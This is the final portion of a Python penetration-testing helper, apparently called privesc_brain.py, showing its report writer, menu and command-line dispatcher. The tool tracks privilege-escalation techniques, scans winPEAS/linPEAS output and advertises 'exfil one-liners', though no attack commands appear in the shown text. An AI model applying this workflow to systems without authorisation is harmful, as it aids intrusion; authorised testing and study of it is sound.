            lines.append(f"| {osname} | {t['title']} | {ev} | {w}/{w+f if w+f else 0} | {rate} |")
    txt = "\n".join(lines) + "\n"
    with open(REPORT_FILE, "w") as f:
        f.write(txt)
    print(f"{C.BOLD_GREEN}✔ report -> {REPORT_FILE}{C.RESET}")


# ---------------------------------------------------------------------------
# Menu + CLI
# ---------------------------------------------------------------------------
def main_menu(knowledge, ledger):
    while True:
        print(f"\n{C.BOLD_CYAN}┌─ PRIVESC BRAIN ─────────────────────────────────────────────┐{C.RESET}")
        print(f"{C.BOLD_CYAN}│{C.RESET}  1. Checklist — step through techniques, mark worked/failed")
        print(f"{C.BOLD_CYAN}│{C.RESET}  2. Lookup — query a technique or OS")
        print(f"{C.BOLD_CYAN}│{C.RESET}  3. Report — write privesc_brain_report.md")
        print(f"{C.BOLD_CYAN}│{C.RESET}  4. Re-parse writeups")
        print(f"{C.BOLD_CYAN}│{C.RESET}  5. Scan enum output (winPEAS/linPEAS) — shortlist techniques")
        print(f"{C.BOLD_CYAN}│{C.RESET}  6. Target enum cheat — winPEAS/linPEAS run + exfil one-liners")
        print(f"{C.BOLD_CYAN}│{C.RESET}  {C.BOLD_RED}0{C.RESET}. Quit")
        print(f"{C.BOLD_CYAN}└─────────────────────────────────────────────────────────────┘{C.RESET}")
        choice = input(f"{C.BOLD_CYAN}👉 {C.RESET}").strip().lower()
        if choice in ("1", "checklist"):
            osf = input(f"{C.BOLD_CYAN}  OS (linux/windows/ad/blank=all): {C.RESET}").strip().lower() or None
            run_checklist(osf, knowledge, ledger)
        elif choice in ("2", "lookup"):
            q = input(f"{C.BOLD_CYAN}  query (technique name / keyword / linux|windows|ad): {C.RESET}").strip()
            hits = find_techniques(q)
            if not hits:
                print(f"{C.BOLD_RED}  ✗ no match for '{q}'{C.RESET}")
            for t in hits:
                print_technique(t, knowledge, ledger)
        elif choice in ("3", "report"):
            gen_report(knowledge, ledger)
        elif choice in ("4", "parse"):
            knowledge = parse_writeups(DEFAULT_WRITEUPS) or knowledge
        elif choice in ("5", "scan"):
            text = read_enum_text([])
            if text:
                scan_enum(text)
        elif choice in ("6", "enum"):
            print_target_enum()
        elif choice in ("0", "q", "quit", "exit"):
            break


def main():
    args = sys.argv[1:]
    knowledge = load_json(KNOWLEDGE_FILE, None)
    ledger = load_json(LEDGER_FILE, default_ledger())

    if not args:
        main_menu(knowledge, ledger)
        return

    cmd = args[0].lower()
    if cmd == "parse":
        parse_writeups(DEFAULT_WRITEUPS)
    elif cmd == "checklist":
        osf = args[1].lower() if len(args) > 1 else None
        run_checklist(osf, knowledge, ledger)
    elif cmd == "lookup":
        q = " ".join(args[1:]) if len(args) > 1 else input("query: ")
        hits = find_techniques(q)
        if not hits:
            print(f"{C.BOLD_RED}✗ no match for '{q}'{C.RESET}")
        for t in hits:
            print_technique(t, knowledge, ledger)
    elif cmd == "report":
        gen_report(knowledge, ledger)
    elif cmd == "scan":
        text = read_enum_text(args[1:])
        if text:
            scan_enum(text)
    elif cmd == "enum":
        print_target_enum()
    else:
        print("usage: privesc_brain.py [parse|checklist [os]|lookup <q>|report|scan [file]|enum]")


if __name__ == "__main__":
    main()
